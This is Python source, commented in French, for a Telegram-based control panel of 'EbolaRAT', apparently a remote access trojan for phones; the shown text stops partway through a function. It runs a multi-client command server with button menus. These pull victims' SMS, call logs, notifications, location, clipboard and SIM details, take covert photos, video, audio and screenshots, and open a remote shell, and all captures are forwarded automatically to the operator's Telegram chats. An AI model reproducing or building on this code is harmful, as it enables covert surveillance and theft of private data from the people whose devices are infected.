#!/usr/bin/python
# -*- coding: utf-8 -*-
"""
[FIX] Telecommande Telegram d'EbolaRAT (bot + serveur multiclient).

Un seul processus :
  - bot Telegram (python-telegram-bot 21, long polling, aucun port entrant) ;
  - serveur TCP multiclient embarque via ServerControl (demarrable/arretable
    depuis Telegram sans tuer le bot) ;
  - toutes les commandes serveur/client accessibles par boutons inline ;
  - toutes les captures (images, screenshots, audios, videos) sont poussees
    automatiquement dans le(s) chat(s) admin, avec decoupage des fichiers
    volumineux pour respecter la limite Bot API (~50 Mo) ;
  - console web optionnelle (WEB_ENABLED=1) dans le meme processus, sur
    127.0.0.1 derriere un reverse proxy HTTPS (Caddy), avec HTTP Basic Auth.

Configuration via variables d'environnement ou fichier .env (non commite) :
  TELEGRAM_BOT_TOKEN=123456:ABC...
  TELEGRAM_ADMIN_IDS=123456789,987654321
  TELEGRAM_NOTIFY_CHAT_IDS=...        (optionnel, ex: id du groupe)
  EBOLARAT_HOST=0.0.0.0
  EBOLARAT_PORT=3389
  EBOLARAT_TOKEN=...                  (optionnel, recommande)
  EBOLARAT_AUTOSTART=1                (demarre le serveur TCP avec le bot)
  TELEGRAM_MAX_UPLOAD_MB=45
  TELEGRAM_NOTIFY_SESSIONS=0          (1 = notifier connexions/deconnexions)
  TELEGRAM_STATE_FILE=bot_state.json
  WEB_ENABLED=0                       (1 = activer la console web locale)
  WEB_HOST=127.0.0.1
  WEB_PORT=8080
  WEB_USER=admin
  WEB_PASSWORD=...                    (obligatoire si WEB_ENABLED=1)
  EBOLARAT_CONTROL_URL=...            (mode console autonome : controle distant)
  EBOLARAT_CONTROL_TOKEN=...          (jeton interne fourni par le superviseur web)
"""

import asyncio
import json
import logging
import os
import sys
from dataclasses import dataclass
from pathlib import Path

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, InputFile, Update
from telegram.constants import ChatAction
from telegram.error import BadRequest, NetworkError, RetryAfter, TimedOut
from telegram.ext import (
    Application,
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from media_splitter import (
    DEFAULT_MAX_UPLOAD_BYTES,
    PHOTO_SAFE_BYTES,
    cleanup_plan,
    ffmpeg_available,
    prepare_for_telegram,
    reassembly_hint,
)
from telegram_control import RemoteServerControl, ServerControl
from web_console import WebConsole

BASE_DIR = Path(__file__).resolve().parent
LOG = logging.getLogger("ebolarat_bot")

# --- commandes client (boutons sans argument) ------------------------------
CLIENT_COMMANDS = {
    "devinfo": "deviceInfo",
    "getip": "getIP",
    "getmac": "getMACAddress",
    "getsim": "getSimDetails",
    "getclip": "getClipData",
    "camlist": "camList",
    "loc": "getLocation",
    "sms_in": "getSMS inbox",
    "sms_sent": "getSMS sent",
    "calllogs": "getCallLogs",
    "notifs": "getNotifications",
    "screenshot": "screenshot",
    "startaudio": "startAudio",
    "stopaudio": "stopAudio",
    "stopvideo": "stopVideo",
    "shell": "shell",
    "shell_quit": "exit",
}

ACTION_LABELS = {
    "deviceinfo": "Informations de l'appareil",
    "getip": "Adresse IP",
    "getmacaddress": "Adresse MAC",
    "getsimdetails": "Détails de la carte SIM",
    "getclipdata": "Presse-papiers",
    "camlist": "Liste des caméras",
    "getlocation": "Localisation",
    "getlocation-result": "Localisation",
    "getsms": "SMS",
    "getsms-data": "Liste des SMS",
    "getcalllogs": "Journal d'appels",
    "getcalllogs-data": "Journal d'appels",
    "getnotifications": "Notifications",
    "getnotifications-data": "Notifications",
    "clearnotifications": "Notifications",
    "startaudio": "Audio",
    "stopaudio": "Audio",
    "audio": "Audio",
    "stopaudio-data": "Audio",
    "startvideo": "Vidéo",
    "stopvideo": "Vidéo",
    "video": "Vidéo",
    "stopvideo-data": "Vidéo",
    "takepic": "Photo",
    "takepic-image": "Photo",
    "screenshot": "Capture d'écran",
    "screencap": "Capture d'écran",
    "screenshot-image": "Capture d'écran",
    "shell": "Shell",
    "shell-result": "Shell",
    "vibrate": "Vibration",
    "error": "Erreur",
    "bye": "Déconnexion",
    "hello": "Connexion",
    "hello-ack": "Connexion",
    "file": "Fichier",
    "file-chunk": "Fichier",
}

KIND_LABELS = {
    "image": "Photo",
    "screenshot": "Capture d'écran",
    "audio": "Audio",
    "video": "Vidéo",
    "file": "Fichier",
}


# ===========================================================================
# Configuration
# ===========================================================================
@dataclass
class BotConfig:
    token: str
    admin_ids: set
    notify_chat_ids: set
    host: str = "0.0.0.0"
    port: int = 3389
    auth_token: str = None
    autostart: bool = True
    max_upload_bytes: int = DEFAULT_MAX_UPLOAD_BYTES
    notify_sessions: bool = False
    state_file: Path = BASE_DIR / "bot_state.json"
    pending_file: Path = None
    proxy_url: str = ""
    web_enabled: bool = False
    web_host: str = "127.0.0.1"
    web_port: int = 8080
    web_user: str = "admin"
    web_password: str = ""
    control_url: str = ""
    control_token: str = ""


def load_dotenv(path=".env"):
    """Charge un fichier .env simple (KEY=VALUE), sans ecraser l'environnement."""
    candidates = [Path(path), BASE_DIR / ".env"]
    seen = set()
    for candidate in candidates:
        try:
            candidate = candidate.resolve()
        except OSError:
            continue
        if candidate in seen or not candidate.is_file():
            continue
        seen.add(candidate)
        try:
            for raw in candidate.read_text(encoding="utf-8-sig", errors="replace").splitlines():
                line = raw.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, value = line.split("=", 1)
                key = key.strip()
                value = value.strip().strip('"').strip("'")
                if key and key not in os.environ:
                    os.environ[key] = value
        except OSError:
            pass


def _parse_int_set(raw):
    result = set()
    for item in (raw or "").replace(";", ",").split(","):
        item = item.strip()
        if not item:
            continue
        try:
            value = int(item)
        except ValueError:
            raise ValueError(f"ID Telegram invalide: {item!r}")
        if value <= 0:
            raise ValueError(f"ID Telegram invalide: {value}")
        result.add(value)
    return result


def _env_bool(name, default=False):
    raw = os.environ.get(name)
    if raw is None:
        return default
    return raw.strip().lower() in ("1", "true", "yes", "on", "oui")


def load_config():
    load_dotenv()
    token = (os.environ.get("TELEGRAM_BOT_TOKEN") or "").strip()
    admin_ids = _parse_int_set(os.environ.get("TELEGRAM_ADMIN_IDS", ""))
    if not token:
        raise ValueError(
            "TELEGRAM_BOT_TOKEN manquant. Cree un bot avec @BotFather puis definis "
            "TELEGRAM_BOT_TOKEN dans l'environnement ou dans .env")
    if not admin_ids:
        raise ValueError(
            "TELEGRAM_ADMIN_IDS manquant. Mets ton (tes) ID(s) numerique(s) Telegram "
            "separes par des virgules (recupere-les via @userinfobot).")
    notify = _parse_int_set(os.environ.get("TELEGRAM_NOTIFY_CHAT_IDS", ""))
    try:
        port = int(os.environ.get("EBOLARAT_PORT", "3389"))
        if not (1 <= port <= 65535):
            raise ValueError
    except ValueError:
        raise ValueError("EBOLARAT_PORT invalide (1..65535)")
    try:
        max_mb = int(os.environ.get("TELEGRAM_MAX_UPLOAD_MB", "45"))
        if max_mb < 1:
            raise ValueError
    except ValueError:
        raise ValueError("TELEGRAM_MAX_UPLOAD_MB invalide")
    state_path = Path(os.environ.get("TELEGRAM_STATE_FILE", str(BASE_DIR / "bot_state.json")))
    pending_path = Path(os.environ.get(
        "EBOLARAT_PENDING_CMD_FILE", str(state_path.with_name("pending_commands.json"))))
    # Console web optionnelle : desactivee par defaut, ecoute locale uniquement.
    web_enabled = _env_bool("WEB_ENABLED", False)
    web_host = (os.environ.get("WEB_HOST") or "127.0.0.1").strip() or "127.0.0.1"
    try:
        web_port = int(os.environ.get("WEB_PORT", "8080"))
        if not (1 <= web_port <= 65535):
            raise ValueError
    except ValueError:
        raise ValueError("WEB_PORT invalide (1..65535)")
    web_user = (os.environ.get("WEB_USER") or "admin").strip() or "admin"
    web_password = os.environ.get("WEB_PASSWORD") or ""
    if web_enabled and not web_password:
        raise ValueError(
            "WEB_ENABLED=1 mais WEB_PASSWORD est vide : definissez un mot de passe "
            "pour la console web (HTTP Basic Auth, a utiliser derriere HTTPS/Caddy).")
    # Mode controle distant : le bot est lance par la console autonome (ebolarat_web.py)
    # et pilote le serveur de commandes heberge par celle-ci.
    control_url = (os.environ.get("EBOLARAT_CONTROL_URL") or "").strip().rstrip("/")
    control_token = (os.environ.get("EBOLARAT_CONTROL_TOKEN") or "").strip()
    if control_url and not control_token:
        raise ValueError(
            "EBOLARAT_CONTROL_URL est defini mais EBOLARAT_CONTROL_TOKEN est vide : "
            "lancez le bot depuis la console web (ebolarat_web.py).")
    if control_url and not (control_url.startswith("http://")
                            or control_url.startswith("https://")):
        raise ValueError("EBOLARAT_CONTROL_URL invalide (http:// ou https:// attendu).")
    return BotConfig(
        token=token,
        admin_ids=admin_ids,
        notify_chat_ids=notify,
        host=os.environ.get("EBOLARAT_HOST", "0.0.0.0") or "0.0.0.0",
        port=port,
        auth_token=(os.environ.get("EBOLARAT_TOKEN") or "").strip() or None,
        autostart=_env_bool("EBOLARAT_AUTOSTART", True),
        max_upload_bytes=max_mb * 1024 * 1024,
        notify_sessions=_env_bool("TELEGRAM_NOTIFY_SESSIONS", False),
        state_file=state_path,
        pending_file=pending_path,
        proxy_url=(os.environ.get("TELEGRAM_PROXY_URL")
                   or os.environ.get("HTTPS_PROXY")
                   or os.environ.get("https_proxy") or "").strip(),
        web_enabled=web_enabled,
        web_host=web_host,
        web_port=web_port,
        web_user=web_user,
        web_password=web_password,
        control_url=control_url,
        control_token=control_token,
    )


class BotState:
    """Petit etat persistant : chats autorises ayant deja parle au bot."""

    def __init__(self, path):
        self.path = Path(path)
        self.chats = set()
        self._load()

    def _load(self):
        try:
            if self.path.is_file():
                data = json.loads(self.path.read_text(encoding="utf-8"))
                for cid in data.get("chats", []):
                    try:
                        self.chats.add(int(cid))
                    except (TypeError, ValueError):
                        pass
        except Exception:
            LOG.warning("Etat bot illisible (%s), on repart a vide", self.path)

    def _save(self):
        try:
            self.path.parent.mkdir(parents=True, exist_ok=True)
            tmp = self.path.with_name(self.path.name + ".tmp")
            tmp.write_text(json.dumps({"chats": sorted(self.chats)}, indent=2),
                           encoding="utf-8")
            os.replace(tmp, self.path)
        except Exception as e:
            LOG.warning("Sauvegarde etat bot impossible: %s", e)

    def add_chat(self, chat_id):
        if chat_id is None:
            return
        try:
            chat_id = int(chat_id)
        except (TypeError, ValueError):
            return
        if chat_id not in self.chats:
            self.chats.add(chat_id)
            self._save()


# ===========================================================================
# Utilitaires d'affichage
# ===========================================================================
def format_size(num):
    try:
        num = float(num)
    except (TypeError, ValueError):
        return "?"
    for unit in ("o", "Ko", "Mo", "Go"):
        if num < 1024 or unit == "Go":
            if unit == "o":
                return f"{int(num)} {unit}"
            return f"{num:.1f} {unit}"
        num /= 1024.0
    return f"{num:.1f} Go"


def split_message(text, limit=3900):
    """Decoupe un texte long en morceaux <= limit (Telegram max 4096)."""
    text = "" if text is None else str(text)
    if len(text) <= limit:
        return [text] if text else [""]
    chunks = []
    remaining = text
    while len(remaining) > limit:
        cut = remaining.rfind("\n", 0, limit)
        if cut < limit // 2:
            cut = limit
        chunks.append(remaining[:cut])
        remaining = remaining[cut:].lstrip("\n")
    if remaining:
        chunks.append(remaining)
    return chunks


# ===========================================================================
# Bot
# ===========================================================================
class EbolaBot:
    def __init__(self, config):
        self.config = config
        self.remote_mode = bool(getattr(config, "control_url", ""))
        if self.remote_mode:
            self.control = RemoteServerControl(
                config.control_url, getattr(config, "control_token", ""),
                default_host=config.host, default_port=config.port)
        else:
            self.control = ServerControl(
                host=config.host, port=config.port, auth_token=config.auth_token,
                pending_file=getattr(config, "pending_file", None))
        self.state = BotState(config.state_file)
        self.loop = None
        self.queue = None
        self.app = None
        self._dispatcher_task = None
        self.pending = {}            # (chat_id, user_id) -> (action, extra)
        self.shell_session_id = None
        self.web_console = None
        self.control.add_listener(self._on_server_event)

    # --- evenements serveur -> queue asyncio --------------------------------
    def _on_server_event(self, event):
        loop = self.loop
        queue = self.queue
        if loop is None or queue is None or loop.is_closed():
            return
        try:
            loop.call_soon_threadsafe(queue.put_nowait, event)
        except RuntimeError:
            pass

    def _on_remote_lost(self):
        """La console autonome ne repond plus : on arrete proprement le bot."""
        loop = self.loop
        app = self.app
        if loop is None or app is None or loop.is_closed():
            return
        LOG.error("Console web injoignable : arrêt du bot Telegram (contrôle distant perdu).")
        try:
            asyncio.run_coroutine_threadsafe(app.stop(), loop)
        except Exception:
            pass

    # --- autorisation -------------------------------------------------------
    def is_admin(self, update):
        user = update.effective_user
        return bool(user and user.id in self.config.admin_ids)

    def register_chat(self, update):
        chat = update.effective_chat
        if chat is not None and chat.id is not None:
            self.state.add_chat(chat.id)

    def target_chat_ids(self):
        # Si TELEGRAM_NOTIFY_CHAT_IDS est renseigne, il fait foi ; sinon on
        # notifie tous les chats autorises ou un admin a deja parle au bot.
        if self.config.notify_chat_ids:
            return sorted(self.config.notify_chat_ids)
        return sorted(self.state.chats)

    # --- envoi Telegram robuste --------------------------------------------
    async def _retry_call(self, factory, attempts=4):
        last_exc = None
        for attempt in range(attempts):
            try:
                return await factory()
            except RetryAfter as e:
                last_exc = e
                wait = float(getattr(e, "retry_after", 3) or 3) + 0.5
                LOG.warning("Telegram RetryAfter %.1fs", wait)
                await asyncio.sleep(wait)
            except (TimedOut, NetworkError) as e:
                last_exc = e
                if attempt + 1 < attempts:
                    LOG.warning("Telegram reseau (%s), nouvel essai %d/%d",
                                e.__class__.__name__, attempt + 2, attempts)
                    await asyncio.sleep(2.0 + attempt * 2.0)
            except BadRequest:
                raise
        if last_exc:
            raise last_exc
        return None

    async def safe_answer(self, query, text=None, show_alert=False):
        """Repond au callback sans jamais bloquer le traitement du bouton.

        Telegram peut etre lent/injoignable par intermittence : un timeout sur
        answer_callback_query ne doit pas empecher l'action demandee.
        """
        try:
            await query.answer(text=text, show_alert=show_alert,
                               connect_timeout=8, read_timeout=10)
        except Exception as e:
            LOG.warning("answer_callback_query ignore (%s)", e.__class__.__name__)

    async def send_text_to_targets(self, text):
        targets = self.target_chat_ids()
        if not targets:
            return
        chunks = split_message(text)
        app = self.app
        for chat_id in targets:
            for chunk in chunks:
                try:
                    await self._retry_call(lambda c=chunk, cid=chat_id:
                                           app.bot.send_message(
                                               chat_id=cid, text=c,
                                               disable_web_page_preview=True))
                except Exception as e:
                    LOG.warning("send_message chat=%s: %s", chat_id, e)

    async def answer(self, query, text, keyboard=None):
        try:
            await self._retry_call(
                lambda: query.edit_message_text(
                    text=text, reply_markup=keyboard,
                    disable_web_page_preview=True))
        except BadRequest as e:
            if "not modified" not in str(e).lower():
                LOG.debug("edit_message_text: %s", e)
        except Exception as e:
            LOG.warning("edit_message_text: %s", e)

    async def reply(self, message, text, keyboard=None):
        try:
            return await self._retry_call(
                lambda: message.reply_text(
                    text=text, reply_markup=keyboard,
                    disable_web_page_preview=True))
        except Exception as e:
            LOG.warning("reply_text: %s", e)
            return None

    async def edit_text_by_id(self, chat_id, message_id, text, keyboard=None):
        try:
            await self._retry_call(
                lambda: self.app.bot.edit_message_text(
                    chat_id=chat_id, message_id=message_id, text=text,
                    reply_markup=keyboard, disable_web_page_preview=True))
            return True
        except BadRequest as e:
            if "not modified" not in str(e).lower():
                LOG.debug("edit_message_text: %s", e)
            return True
        except Exception as e:
            LOG.warning("edit_message_text: %s", e)
            return False

    # --- menus --------------------------------------------------------------
    def kb_main(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("Clients", callback_data="menu:sessions"),
             InlineKeyboardButton("Commandes", callback_data="menu:cmds")],
            [InlineKeyboardButton("Serveur", callback_data="menu:server"),
             InlineKeyboardButton("Statut", callback_data="menu:status")],
            [InlineKeyboardButton("Journal du client actif", callback_data="menu:logs")],
        ])

    def kb_back(self, target="menu:main", label="Retour"):
        return InlineKeyboardMarkup([[InlineKeyboardButton(label, callback_data=target)]])

    def kb_sessions(self):
        rows = []
        for s in self.control.sessions():
            label = s["label"] or s["model"] or (s["client_id"] or "?")[:8]
            prefix = "[actif] " if s["is_active"] else ""
            suffix = "" if s["alive"] else " (hors ligne)"
            rows.append([InlineKeyboardButton(
                f"{prefix}#{s['index']} {label}{suffix}",
                callback_data=f"use:{s['session_id'][:8]}")])
        rows.append([InlineKeyboardButton("Actualiser", callback_data="menu:sessions")])
        rows.append([InlineKeyboardButton("Menu principal", callback_data="menu:main")])
        return InlineKeyboardMarkup(rows)

    def active_header(self):
        active = self.control.active_session()
        if active is None:
            return "Aucun client sélectionné. Ouvrez Clients pour en choisir un."
        return f"Client actif : {self.control.describe(active)}"

    def kb_commands(self):
        rows = [
            [InlineKeyboardButton("Informations", callback_data="menu:info"),
             InlineKeyboardButton("Messages et appels", callback_data="menu:comms")],
            [InlineKeyboardButton("Localisation", callback_data="cmd:loc"),
             InlineKeyboardButton("Capture d'écran", callback_data="cmd:screenshot")],
            [InlineKeyboardButton("Photo", callback_data="menu:photo"),
             InlineKeyboardButton("Vidéo", callback_data="menu:video"),
             InlineKeyboardButton("Audio", callback_data="menu:audio")],
            [InlineKeyboardButton("Presse-papiers", callback_data="cmd:getclip"),
             InlineKeyboardButton("Vibration", callback_data="prompt:vibrate"),
             InlineKeyboardButton("Shell", callback_data="cmd:shell")],
            [InlineKeyboardButton("Commande libre", callback_data="prompt:raw")],
        ]
        if self.shell_session_id:
            rows.append([InlineKeyboardButton("Quitter le shell", callback_data="cmd:shell_quit")])
        rows.append([InlineKeyboardButton("Déconnecter ce client", callback_data="confirm:bye")])
        rows.append([InlineKeyboardButton("Menu principal", callback_data="menu:main")])
        return InlineKeyboardMarkup(rows)

    def kb_info(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("Informations de l'appareil", callback_data="cmd:devinfo"),
             InlineKeyboardButton("Adresse IP", callback_data="cmd:getip")],
            [InlineKeyboardButton("Adresse MAC", callback_data="cmd:getmac"),
             InlineKeyboardButton("Détails de la carte SIM", callback_data="cmd:getsim")],
            [InlineKeyboardButton("Presse-papiers", callback_data="cmd:getclip"),
             InlineKeyboardButton("Lister les caméras", callback_data="cmd:camlist")],
            [InlineKeyboardButton("Retour aux commandes", callback_data="menu:cmds")],
        ])

    def kb_comms(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("SMS reçus", callback_data="cmd:sms_in"),
             InlineKeyboardButton("SMS envoyés", callback_data="cmd:sms_sent")],
            [InlineKeyboardButton("Notifications", callback_data="cmd:notifs"),
             InlineKeyboardButton("Journal d'appels", callback_data="cmd:calllogs")],
            [InlineKeyboardButton("Position", callback_data="cmd:loc")],
            [InlineKeyboardButton("Retour aux commandes", callback_data="menu:cmds")],
        ])

    def kb_audio(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("Démarrer l'audio", callback_data="cmd:startaudio"),
             InlineKeyboardButton("Arrêter l'audio", callback_data="cmd:stopaudio")],
            [InlineKeyboardButton("Retour aux commandes", callback_data="menu:cmds")],
        ])

    def kb_photo(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("Caméra 0", callback_data="takepic:0"),
             InlineKeyboardButton("Caméra 1", callback_data="takepic:1"),
             InlineKeyboardButton("Caméra 2", callback_data="takepic:2")],
            [InlineKeyboardButton("Autre numéro", callback_data="prompt:takepic"),
             InlineKeyboardButton("Lister les caméras", callback_data="cmd:camlist")],
            [InlineKeyboardButton("Retour aux commandes", callback_data="menu:cmds")],
        ])

    def kb_video(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("Caméra 0", callback_data="startvid:0"),
             InlineKeyboardButton("Caméra 1", callback_data="startvid:1"),
             InlineKeyboardButton("Caméra 2", callback_data="startvid:2")],
            [InlineKeyboardButton("Autre numéro", callback_data="prompt:startvideo"),
             InlineKeyboardButton("Arrêter la vidéo", callback_data="cmd:stopvideo")],
            [InlineKeyboardButton("Lister les caméras", callback_data="cmd:camlist"),
             InlineKeyboardButton("Retour aux commandes", callback_data="menu:cmds")],
        ])

    def kb_shell(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("Quitter le shell", callback_data="cmd:shell_quit")],
        ])

    def kb_confirm(self, yes_data, no_data="menu:main",
                   yes_label="Oui", no_label="Non"):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton(yes_label, callback_data=yes_data),
             InlineKeyboardButton(no_label, callback_data=no_data)],
        ])

    def server_status_text(self):
        st = self.control.status()
        lines = []
        lines.append("Panneau du serveur")
        lines.append("Serveur : " + ("démarré" if st["running"] else "arrêté"))
        lines.append(f"Écoute : {st['host']}:{st['port']}")
        lines.append(f"Clients connectés : {st['session_count']}")
        lines.append(f"Commandes en attente : {st.get('pending_commands', 0)}")
        active = st.get("active")
        if active:
            label = active.get("label") or active.get("model") or (active.get("client_id") or "?")[:8]
            lines.append(f"Client actif : {label} ({active.get('client_id') or '?'})")
        else:
            lines.append("Client actif : aucun")
        if "dumps_files" in st:
            lines.append(f"Fichiers Dumps : {st.get('dumps_files', 0)} "
                         f"({format_size(st.get('dumps_size_bytes', 0))})")
        if st.get("disk_free_bytes") is not None:
            lines.append(f"Espace disque libre : {format_size(st['disk_free_bytes'])}")
        lines.append("Découpage vidéo ffmpeg : "
                     + ("disponible" if ffmpeg_available() else "absent (parties binaires)"))
        if st.get("last_error"):
            lines.append(f"Dernière erreur : {st['last_error']}")
        return "\n".join(lines)

    def kb_server(self):
        running = self.control.running
        rows = []
        if running:
            rows.append([InlineKeyboardButton("Arrêter le serveur", callback_data="confirm:srv_stop"),
                         InlineKeyboardButton("Redémarrer le serveur", callback_data="confirm:srv_restart")])
        else:
            rows.append([InlineKeyboardButton("Démarrer le serveur", callback_data="srv:start"),
                         InlineKeyboardButton("Actualiser", callback_data="menu:server")])
        rows.append([InlineKeyboardButton("Clients", callback_data="menu:sessions"),
                     InlineKeyboardButton("Diffuser une commande", callback_data="prompt:broadcast")])
        rows.append([InlineKeyboardButton("Nommer le client actif", callback_data="prompt:label_active"),
                     InlineKeyboardButton("Supprimer un nom", callback_data="prompt:unlabel")])
        rows.append([InlineKeyboardButton("Journal du client actif", callback_data="menu:logs"),
                     InlineKeyboardButton("Déconnecter un client", callback_data="prompt:bye_ref")])
        rows.append([InlineKeyboardButton("Menu principal", callback_data="menu:main")])
        return InlineKeyboardMarkup(rows)

    @staticmethod
    def describe_command(command):
        cmd = (command or "").strip()
        low = cmd.lower()
        if low.startswith("takepic "):
            return f"Photo (caméra {cmd.split(None, 1)[1]})"
        if low.startswith("startvideo "):
            return f"Démarrage vidéo (caméra {cmd.split(None, 1)[1]})"
        if low.startswith("vibrate "):
            return f"Vibration ({cmd.split(None, 1)[1]} fois)"
        if low == "getsms inbox":
            return "SMS reçus"
        if low == "getsms sent":
            return "SMS envoyés"
        labels = {
            "deviceinfo": "Informations de l'appareil",
            "getip": "Adresse IP",
            "getmacaddress": "Adresse MAC",
            "getsimdetails": "Détails de la carte SIM",
            "getclipdata": "Presse-papiers",
            "camlist": "Liste des caméras",
            "getlocation": "Localisation",
            "getcalllogs": "Journal d'appels",
            "getnotifications": "Notifications",
            "clearnotifications": "Notifications",
            "screenshot": "Capture d'écran",
            "screencap": "Capture d'écran",
            "startaudio": "Démarrage de l'audio",
            "stopaudio": "Arrêt de l'audio",
            "stopvideo": "Arrêt de la vidéo",
            "shell": "Mode shell",
            "exit": "Quitter le shell",
        }
        return labels.get(low, cmd)

    # --- handlers commandes ------------------------------------------------
    async def cmd_start(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        text = ("Bienvenue dans la télécommande EbolaRAT.\n\n"
                "Utilisation :\n"
                "1. Ouvrez Clients et sélectionnez l'appareil à piloter.\n"
                "2. Ouvrez Commandes pour envoyer une action au client sélectionné.\n"
                "3. Les réponses, photos, vidéos et audios arrivent automatiquement dans ce chat.\n\n"
                + self.server_status_text())
        await self.reply(update.message, text, self.kb_main())

    async def cmd_status(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message, self.server_status_text(), self.kb_server())

    async def cmd_sessions(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message, self.sessions_text(), self.kb_sessions())

    async def cmd_help(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message,
                         "Aide\n\n"
                         "Commandes disponibles :\n"
                         "/start - menu principal\n"
                         "/status - état du serveur\n"
                         "/sessions - liste des clients\n"
                         "/help - cette aide\n\n"
                         "Vous pouvez aussi écrire directement une commande : elle sera "
                         "envoyée au client actif (ou au shell si le mode shell est actif).",
                         self.kb_main())

    async def cmd_unknown(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message,
                         "Commande inconnue. Utilisez /start pour ouvrir le menu.",
                         self.kb_main())

    def sessions_text(self):
        if not self.control.running:
            return "Clients\nLe serveur est arrêté. Ouvrez Serveur pour le démarrer."
        sessions = self.control.sessions()
        if not sessions:
            return "Clients\nAucun client connecté pour le moment."
        lines = ["Clients connectés :"]
        for s in sessions:
            label = s["label"] or "-"
            prefix = "[actif] " if s["is_active"] else ""
            suffix = "" if s["alive"] else " (hors ligne)"
            lines.append(
                f"{prefix}#{s['index']} {label} | {s['model']} | "
                f"{(s['client_id'] or '?')[:8]} | {s['state']}{suffix}")
        lines.append("")
        lines.append("Sélectionnez un client ci-dessous pour le piloter.")
        return "\n".join(lines)

    # --- texte libre / saisies en attente -----------------------------------
    def friendly_error(self, res):
        err = "" if res is None else str(res)
        low = err.lower()
        if ("aucun terminal actif" in low or "aucun client" in low
                or "reference vide" in low):
            return "Aucun client sélectionné. Ouvrez Clients pour en choisir un."
        if "serveur arrete" in low or "serveur arrêté" in low:
            return "Le serveur est arrêté. Ouvrez Serveur pour le démarrer."
        return err

    def error_keyboard(self, res):
        low = ("" if res is None else str(res)).lower()
        if ("aucun terminal actif" in low or "aucun client" in low
                or "reference vide" in low):
            return self.kb_back("menu:sessions", "Choisir un client")
        if "serveur arrete" in low or "serveur arrêté" in low:
            return self.kb_back("menu:server", "Ouvrir Serveur")
        return None

    def cancel_keyboard(self):
        return InlineKeyboardMarkup([[InlineKeyboardButton("Annuler", callback_data="cancel")]])

    def send_command_to_active(self, command):
        """Envoie une commande au client actif, retourne (ok, texte, clavier)."""
        if not self.control.running:
            return (False, "Le serveur est arrêté. Ouvrez Serveur pour le démarrer.",
                    self.kb_back("menu:server", "Ouvrir Serveur"))
        if self.shell_session_id and command not in ("exit", "shell"):
            return (False,
                    "Le mode shell est actif. Quittez le shell avant d'envoyer une autre commande.",
                    self.kb_shell())
        ok, res = self.control.send(command)
        if ok:
            label = self.describe_command(command)
            if isinstance(res, str):
                # [FIX v21] commande mise en attente (client momentanement
                # deconnecte/gele) : elle partira automatiquement a la reconnexion.
                return True, f"{res}\nAction : {label}.", None
            desc = self.control.describe(res)
            text = f"Commande envoyée à {desc} : {label}."
            kb = None
            if command == "shell":
                self.shell_session_id = res.session_id
                text += ("\nLe mode shell est actif. Écrivez vos commandes en texte libre, "
                         "puis utilisez Quitter le shell pour en sortir.")
                kb = self.kb_shell()
            elif command == "exit":
                self.shell_session_id = None
            return True, text, kb
        err = self.friendly_error(res)
        return False, f"Impossible d'envoyer la commande : {err}", self.error_keyboard(res)

    async def execute_client_command(self, query, command):
        """Commande lancee depuis un bouton de menu : reponse dans un nouveau
        message, le menu reste ouvert pour enchainer les actions."""
        # [FIX v23] l'acces socket/control peut bloquer (SO_SNDTIMEO 30 s) :
        # hors de la boucle asyncio pour ne pas geler tout le bot.
        ok, text, kb = await asyncio.to_thread(self.send_command_to_active, command)
        target = query.message
        if target is not None:
            await self.reply(target, text, kb)

    async def finish_prompt(self, chat_id, prompt_msg_id, text, keyboard=None):
        if prompt_msg_id:
            edited = await self.edit_text_by_id(chat_id, prompt_msg_id, text, keyboard)
            if edited:
                return
        try:
            await self._retry_call(lambda: self.app.bot.send_message(
                chat_id=chat_id, text=text, reply_markup=keyboard,
                disable_web_page_preview=True))
        except Exception as e:
            LOG.warning("send_message prompt: %s", e)

    async def on_text(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        message = update.message
        if message is None or message.text is None:
            return
        text = message.text.strip()
        if not text:
            return
        key = (update.effective_chat.id, update.effective_user.id)
        pending = self.pending.pop(key, None)
        if pending:
            action, extra, prompt_chat_id, prompt_msg_id = pending
            await self.handle_pending(update, action, extra, text,
                                      prompt_chat_id, prompt_msg_id)
            return
        # mode shell : tout texte part au client actif (resultat en evenement)
        if self.shell_session_id:
            active = self.control.active_session()
            if active and active.session_id == self.shell_session_id:
                ok, res = await asyncio.to_thread(self.control.send, text)
                if not ok:
                    await self.reply(message, self.friendly_error(res), self.kb_shell())
                return
            self.shell_session_id = None
        if not self.control.running:
            await self.reply(message,
                             "Le serveur est arrêté. Ouvrez Serveur pour le démarrer.",
                             self.kb_back("menu:server", "Ouvrir Serveur"))
            return
        ok, msg, kb = await asyncio.to_thread(self.send_command_to_active, text)
        await self.reply(message, msg, kb)

    async def handle_pending(self, update, action, extra, text,
                             prompt_chat_id=None, prompt_msg_id=None):
        chat_id = prompt_chat_id or update.effective_chat.id
        key = (update.effective_chat.id, update.effective_user.id)

        def keep_prompt(error_text):
            self.pending[key] = (action, extra, chat_id, prompt_msg_id)

        if action == "vibrate":
            try:
                n = int(text)
                if not (1 <= n <= 10):
                    raise ValueError
            except ValueError:
                keep_prompt(None)
                await self.finish_prompt(
                    chat_id, prompt_msg_id,
                    "Nombre invalide. Envoyez un nombre entre 1 et 10.",
                    self.cancel_keyboard())
                return
            ok, res, kb = await asyncio.to_thread(
                self.send_command_to_active, f"vibrate {n}")
            await self.finish_prompt(chat_id, prompt_msg_id, res, kb)
        elif action in ("takepic", "startvideo"):
            try:
                cam = int(text)
                if cam < 0:
                    raise ValueError
            except ValueError:
                keep_prompt(None)
                await self.finish_prompt(
                    chat_id, prompt_msg_id,
